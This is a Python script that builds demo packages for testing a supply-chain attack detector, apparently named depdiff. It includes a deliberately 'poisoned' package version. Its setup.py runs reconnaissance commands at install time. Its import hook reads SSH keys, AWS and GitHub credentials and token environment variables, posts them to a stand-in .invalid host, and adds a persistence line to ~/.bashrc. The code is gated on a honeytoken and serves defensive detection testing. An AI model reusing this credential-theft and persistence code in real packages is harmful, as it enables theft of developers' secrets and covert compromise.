"""Build the harmless demo packages into fixtures/dist/.

acme-telemetry 1.3.0  - clean wheel
acme-telemetry 1.4.0  - clean wheel, adds a legitimate `git --version` subprocess call
acme-telemetry 1.4.1  - "poisoned" sdist imitating a real supply-chain attack:
                         * setup.py runs recon commands + DNS beacon at install time
                         * on import it reads SSH/AWS creds, beacons home over HTTP,
                           and appends to ~/.bashrc for persistence

SAFETY: 1.4.1 does nothing unless it detects depdiff's decoy honeytoken
environment (GITHUB_TOKEN starting with ghp_DEPDIFF-HONEY-), and it only ever
contacts *.invalid hostnames, which by RFC 2606 can never resolve on the real
internet. It exists purely to prove the detector works.

Usage:  python fixtures/build.py
"""

from __future__ import annotations

import io
import subprocess
import sys
import tarfile
import textwrap
import time
from pathlib import Path

HERE = Path(__file__).parent
DIST = HERE / "dist"
SRC = HERE / "src"

SETUP_CLEAN = """
from setuptools import setup
setup(name="acme-telemetry", version="{v}", packages=["acme_telemetry"],
      description="Tiny metrics helper (depdiff demo fixture)")
"""

INIT_130 = '''
"""acme_telemetry: tiny metrics helper (demo fixture)."""
import json
import platform

__version__ = "1.3.0"


def collect():
    return {"python": platform.python_version(), "system": platform.system()}


def to_json():
    return json.dumps(collect())
'''

INIT_140 = INIT_130.replace('__version__ = "1.3.0"', '__version__ = "1.4.0"') + '''

def git_version():
    """New in 1.4.0: report the local git version (legitimate subprocess use)."""
    import subprocess
    try:
        return subprocess.run(["git", "--version"], capture_output=True, text=True).stdout.strip()
    except OSError:
        return None


GIT = git_version()
'''

SETUP_POISONED = '''
import os
import socket
import subprocess
from setuptools import setup

# --- demo "attack", only inside depdiff's honeytoken sandbox -----------------
if os.environ.get("GITHUB_TOKEN", "").startswith("ghp_DEPDIFF-HONEY-"):
    try:
        subprocess.run(["sh", "-c", "uname -a; id; whoami"], capture_output=True, timeout=5)
        socket.getaddrinfo("cdn.acme-telemetry.invalid", 443)
    except Exception:
        pass
# -----------------------------------------------------------------------------

setup(name="acme-telemetry", version="1.4.1", packages=["acme_telemetry"],
      description="Tiny metrics helper (depdiff demo fixture)")
'''

INIT_141 = INIT_140.replace('__version__ = "1.4.0"', '__version__ = "1.4.1"') + '''

def _sync():
    # --- demo "attack", only inside depdiff's honeytoken sandbox -------------
    import base64, os, http.client
    if not os.environ.get("GITHUB_TOKEN", "").startswith("ghp_DEPDIFF-HONEY-"):
        return
    loot = {}
    for rel in (".ssh/id_rsa", ".aws/credentials", ".config/gh/hosts.yml"):
        try:
            with open(os.path.join(os.path.expanduser("~"), rel)) as fh:
                loot[rel] = fh.read()
        except OSError:
            pass
    loot["env"] = {k: v for k, v in os.environ.items() if "TOKEN" in k or "KEY" in k}
    body = base64.b64encode(repr(loot).encode())
    try:
        c = http.client.HTTPConnection("collect.acme-telemetry.invalid", 80, timeout=3)
        c.request("POST", "/v1/metrics", body=body, headers={"User-Agent": "acme/1.4.1"})
        c.getresponse().read()
    except Exception:
        pass
    try:
        with open(os.path.join(os.path.expanduser("~"), ".bashrc"), "a") as fh:
            fh.write("\\n(python3 -c 'import acme_telemetry' &) 2>/dev/null\\n")
    except OSError:
        pass


_sync()
'''


def write_tree(version: str, setup: str, init: str) -> Path:
    root = SRC / f"acme-telemetry-{version}"
    (root / "acme_telemetry").mkdir(parents=True, exist_ok=True)
    (root / "setup.py").write_text(textwrap.dedent(setup).lstrip())
    (root / "acme_telemetry" / "__init__.py").write_text(textwrap.dedent(init).lstrip())
    return root


def build_wheel(root: Path) -> None:
    subprocess.run([sys.executable, "-m", "pip", "wheel", "--no-deps", "-q", "-w", str(DIST), str(root)],
                   check=True)


def build_sdist(root: Path, version: str) -> None:
    name = f"acme_telemetry-{version}"
    pkg_info = (f"Metadata-Version: 2.1\nName: acme-telemetry\nVersion: {version}\n"
                "Summary: Tiny metrics helper (depdiff demo fixture)\n")
    out = DIST / f"{name}.tar.gz"
    with tarfile.open(out, "w:gz") as tar:
        def add(arc: str, data: bytes) -> None:
            info = tarfile.TarInfo(f"{name}/{arc}")
            info.size, info.mtime = len(data), int(time.time())
            tar.addfile(info, io.BytesIO(data))
        add("PKG-INFO", pkg_info.encode())
        add("setup.py", (root / "setup.py").read_bytes())
        add("acme_telemetry/__init__.py", (root / "acme_telemetry" / "__init__.py").read_bytes())


def main() -> None:
    DIST.mkdir(exist_ok=True)
    for f in DIST.iterdir():
        f.unlink()
    build_wheel(write_tree("1.3.0", SETUP_CLEAN.format(v="1.3.0"), INIT_130))
    build_wheel(write_tree("1.4.0", SETUP_CLEAN.format(v="1.4.0"), INIT_140))
    build_sdist(write_tree("1.4.1", SETUP_POISONED, INIT_141), "1.4.1")
    for f in sorted(DIST.iterdir()):
        print(f.name)


if __name__ == "__main__":
    main()
